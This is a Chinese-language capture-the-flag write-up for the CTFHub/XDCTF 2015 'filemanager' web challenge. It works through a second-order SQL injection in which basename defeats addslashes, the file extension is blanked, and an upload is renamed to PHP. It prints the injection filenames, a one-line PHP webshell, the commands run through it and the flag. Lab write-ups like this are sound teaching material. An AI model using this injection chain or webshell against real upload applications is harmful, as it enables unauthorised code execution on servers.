---
layout: null
---

### 题目名称：filemanager

题目来源：CTFHub（原题：XDCTF 2015-Web-filemanager）

题目类别：Web

题目描述：

首页是一个文件管理页面，三块功能：删除文件、重命名文件、上传文件。

```html
<!DOCTYPE html>
<html>
<head>
    <title>file manage</title>
    <base href="./">
    <meta charset="utf-8" />
</head>
<body>
    <h3>Control</h3>
    <ul style="list-style: none;">
        <li><a href="./delete.php">Delete file</a></li>
        <li><a href="./rename.php">Rename file</a></li>
    </ul>

    <h3>Content</h3>
    <form action="./upload.php" method="post" enctype="multipart/form-data">
        <input type="file" name="upfile">
        <input type="submit" value="upload file">
    </form>
    <!-- source: /www.zip -->
</body>
</html>
```

注释里给了源码地址，实际地址是 /www.tar.gz，也可以下这里的附件：[www.tar.gz](Ch-file-wp50-www.tar.gz)。

### 解题思路

源码里有四个 php：common.inc.php、upload.php、rename.php、delete.php。

common.inc.php 把所有输入过了一遍 addslashes：

```php
$req = array();
foreach (array($_GET, $_POST, $_COOKIE) as $global_var) {
    foreach ($global_var as $key => $value) {
        is_string($value) && $req[$key] = addslashes($value);
    }
}
define("UPLOAD_DIR", "upload/");
```

upload.php 有后缀白名单，只能是 gif、jpg、png、zip、txt，传不了 php。文件名部分又 addslashes 了一次：

```php
$name = basename($file["name"]);
$path_parts = pathinfo($name);
if (!in_array($path_parts["extension"], array("gif", "jpg", "png", "zip", "txt"))) {
    exit("error extension");
}
$path_parts["extension"] = "." . $path_parts["extension"];
$name = $path_parts["filename"] . $path_parts["extension"];
$path_parts['filename'] = addslashes($path_parts['filename']);
$sql = "select * from `file` where `filename`='{$path_parts['filename']}' and `extension`='{$path_parts['extension']}'";
...
$sql = "insert into `file` ( `filename`, `view`, `extension`) values( '{$path_parts['filename']}', 0, '{$path_parts['extension']}')";
```

rename.php 是重点：

```php
$result = $db->query("select * from `file` where `filename`='{$req['oldname']}'");
...
$result = $result->fetch_assoc();
$req['newname'] = basename($req['newname']);
$re = $db->query("update `file` set `filename`='{$req['newname']}', `oldname`='{$result['filename']}' where `fid`={$result['fid']}");
if (!$re) {
    print_r($db->error);
    exit;
}
$oldname = UPLOAD_DIR . $result["filename"] . $result["extension"];
$newname = UPLOAD_DIR . $req["newname"] . $result["extension"];
if (file_exists($oldname)) {
    rename($oldname, $newname);
}
```

这里有三个点：

一是二次注入。update 里的 oldname 用的是 $result['filename']，也就是从数据库里取出来的值，没有再走一遍 addslashes。只要这个值里带单引号，update 的字符串就被闭合了。

二是 addslashes 被 basename 架空了。upload 时文件名先 addslashes 再入库，单引号会变成 \'。但 basename 把反斜杠当路径分隔符，所以入库的值里反斜杠被吃掉，单引号原样留下来。

三是 rename 的 oldname 和 newname 用的是同一个扩展名 $result['extension']，正常情况没法把 txt 改成 php。只有把 extension 注入成空字符串才行。

而空扩展名之后还有个坑：数据库里的 filename 会比磁盘上的真实文件名少一个后缀，file_exists 就过不了。解决办法是再传一个和数据库里 filename 同名的文件，让磁盘上真的有这个路径。

### 详细步骤

1. 下载源码

    ```
    curl.exe -o www.tar.gz "http://challenge-ff58e28b65bf948b.sandbox.ctfhub.com:10800/www.tar.gz"
    tar -xzf www.tar.gz
    ```

    解开得到 common.inc.php、upload.php、rename.php、delete.php、index.php、xdctf.sql。

2. 先上传一个专门用来注入的文件

    文件名带单引号，并把 extension 赋空。因为 basename 会吃掉反斜杠，单引号能原样进库。

    ```
    q5167',`extension`='' where `fid`>0 #.txt
    ```

    上传后返回 /upload/q5167',`extension`='' where `fid`>0 #.txt。

3. 重命名它，触发二次注入

    ```
    oldname = q5167',`extension`='' where `fid`>0 #
    newname = q5167.txt
    ```

    实际执行的 update 变成：

    ```sql
    update `file` set `filename`='q5167.txt', `oldname`='q5167',`extension`='' where `fid`>0 #' where `fid`=23
    ```

    井号把尾巴注释掉，结果是把全表 extension 清空，这一行的 filename 变成 q5167.txt。

4. 上传真正的木马，文件名取 q5167.txt

    ```php
    <?php system($_GET['c']); ?>
    ```

    这时磁盘上就有了 /upload/q5167.txt，和数据库里那一行的 filename 完全对上。

5. 再重命名成 php

    ```
    oldname = q5167.txt
    newname = shq5167.php
    ```

    $oldname = upload/q5167.txt（存在），$newname = upload/shq5167.php（扩展名为空，直接是 .php），rename 成功。

    ```
    /upload/shq5167.php?c=id
    ```

    返回 uid=82(www-data)，拿到 webshell。

6. 读 flag

    flag 文件名是随机后缀，不能直接 cat /flag：

    ```
    /upload/shq5167.php?c=cat /flag*
    ```

    得到 ctfhub{b8271a89c1d1a64249dd5323}，获得flag

### Payload

```
上传文件名： q5167',`extension`='' where `fid`>0 #.txt
rename：    oldname = q5167',`extension`='' where `fid`>0 #   newname = q5167.txt
再上传：    q5167.txt  内容 <?php system($_GET['c']); ?>
rename：    oldname = q5167.txt   newname = shq5167.php
```

### flag

ctfhub{b8271a89c1d1a64249dd5323}

### 总结&反思
